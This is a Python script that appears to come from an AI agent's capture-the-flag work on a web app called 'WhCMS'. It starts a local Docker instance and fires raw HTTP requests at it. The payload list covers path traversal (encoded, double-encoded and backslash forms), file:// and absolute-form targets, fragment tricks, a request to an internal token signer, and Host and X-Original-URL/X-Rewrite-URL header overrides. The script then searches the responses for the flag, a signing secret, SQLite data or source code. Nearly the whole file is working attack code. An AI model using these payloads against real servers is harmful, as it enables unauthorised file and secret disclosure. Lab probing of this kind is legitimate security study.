#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import shutil
import signal
import socket
import subprocess
from pathlib import Path

import static_registration_boundary_probe as stack


ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "http_request_target_normalization_probe"
NONCE = f"codex09_http_target_{os.getpid()}"


def configure_stack() -> None:
    stack.OUT = OUT
    stack.RUNTIME = OUT / "runtime"
    stack.NAME = f"whcms-codex09-http-target-{os.getpid()}"


def raw_request(port: int, request_target: str, method: str = "GET", extra_headers: list[str] | None = None) -> dict:
    headers = [
        f"{method} {request_target} HTTP/1.1",
        "Host: example.test",
        f"User-Agent: {NONCE}",
        "Connection: close",
    ]
    if extra_headers:
        headers.extend(extra_headers)
    raw = ("\r\n".join(headers) + "\r\n\r\n").encode()
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=5) as sock:
            sock.sendall(raw)
            sock.settimeout(5)
            chunks = []
            while True:
                try:
                    chunk = sock.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                chunks.append(chunk)
    except Exception as exc:
        return {"target": request_target, "method": method, "error": repr(exc)}
    body = b"".join(chunks)
    head, _, rest = body.partition(b"\r\n\r\n")
    text = body[:1600].decode("utf-8", "replace")
    markers = []
    for label, needle in {
        "local_flag": b"NHNC{STATIC_BOUNDARY_LOCAL_FLAG}",
        "asset_css": b".topbar",
        "asset_js": b"WebSocket",
        "login_template": b"Sign in - WhCMS",
        "public_key": b"WHUOV10",
        "signer_secret": b"dummysecret",
        "sqlite": b"SQLite format 3",
        "readflag_source": b"fopen(\"/flag.txt\"",
        "server_error": b"Server error",
    }.items():
        if needle in body:
            markers.append(label)
    return {
        "target": request_target,
        "method": method,
        "status_line": head.splitlines()[0].decode("utf-8", "replace") if head else "",
        "header_sample": head.decode("utf-8", "replace")[:800],
        "body_len": len(rest),
        "markers": sorted(set(markers)),
        "sample": text,
    }


def targets() -> list[tuple[str, str, list[str] | None]]:
    base = [
        ("/assets/style.css", "GET", None),
        ("http://example.test/assets/style.css", "GET", None),
        ("http://example.test/assets/%2e%2e/views/login.html", "GET", None),
        ("http://127.0.0.1:9100/sign-token", "GET", None),
        ("file:///assets/style.css", "GET", None),
        ("file:///../../flag.txt", "GET", None),
        ("//assets/style.css", "GET", None),
        ("//example.test/assets/style.css", "GET", None),
        ("/assets#../../flag.txt", "GET", None),
        ("/assets/style.css#../../flag.txt", "GET", None),
        ("/assets/%2e%2e/views/login.html", "GET", None),
        ("/assets/%2e%2e%2fviews%2flogin.html", "GET", None),
        ("/assets/%252e%252e%252fviews%252flogin.html", "GET", None),
        ("/assets/..%5c..%5cflag.txt", "GET", None),
        ("/public-key#../../flag.txt", "GET", None),
        ("http://example.test/public-key#../../flag.txt", "GET", None),
        ("/post/1#../../flag.txt", "GET", None),
        ("http://example.test/post/1?file=/flag.txt", "GET", None),
        ("*", "OPTIONS", None),
        ("example.test:3000", "CONNECT", None),
        ("/assets/style.css", "GET", ["Host: 127.0.0.1:9100"]),
        ("/assets/style.css", "GET", ["X-Original-URL: /flag.txt", "X-Rewrite-URL: /flag.txt"]),
    ]
    return base


def main() -> int:
    configure_stack()
    if OUT.exists():
        shutil.rmtree(OUT)
    OUT.mkdir(parents=True, exist_ok=True)
    stack.prepare_runtime()
    # Override the local marker after stack.prepare_runtime; start_stack writes its own marker,
    # but response classification only relies on absense/presence in HTTP output.
    port = stack.free_port()
    proc: subprocess.Popen[bytes] | None = None
    try:
        proc = stack.start_stack(port)
        stack.wait_ready(proc, port)
        rows = [raw_request(port, target, method, headers) for target, method, headers in targets()]
    finally:
        stack.run(["docker", "rm", "-f", stack.NAME], timeout=20)
        if proc and proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
    report = {"nonce": NONCE, "port": port, "rows": rows}
    interesting = [
        row
        for row in rows
        if row.get("markers")
        or row.get("status_line", "").split(" ")[1:2] not in [["404"], ["400"], ["405"]]
    ]
    summary = {
        "nonce": NONCE,
        "case_count": len(rows),
        "interesting": interesting,
        "flag_or_secret_hits": [
            row
            for row in rows
            if any(m in row.get("markers", []) for m in ["local_flag", "signer_secret", "sqlite", "readflag_source"])
        ],
    }
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
